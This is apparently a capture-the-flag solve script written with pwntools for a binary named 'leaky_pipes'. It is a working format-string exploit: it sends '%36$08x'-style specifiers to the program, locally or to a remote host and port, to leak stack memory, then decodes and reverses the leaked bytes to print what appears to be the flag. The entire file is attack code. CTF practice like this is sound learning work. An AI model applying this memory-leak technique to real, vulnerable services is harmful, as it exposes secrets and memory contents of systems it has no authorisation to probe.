from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./leaky_pipes"
exe = ELF(_path)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def main():
    payload = b''

    for i in range(36, 45):
        payload = b'%' + str(i).encode() + b'$08x' + payload
    payload += b'|'
    chall.sendlineafter(b';) >> ', payload)
    chall.recvuntil(b'mine :p\n')
    print(bytes.fromhex(chall.recvuntil(b'|')[:-1].decode())[::-1])
    chall.interactive()

if __name__ == "__main__":
    main()
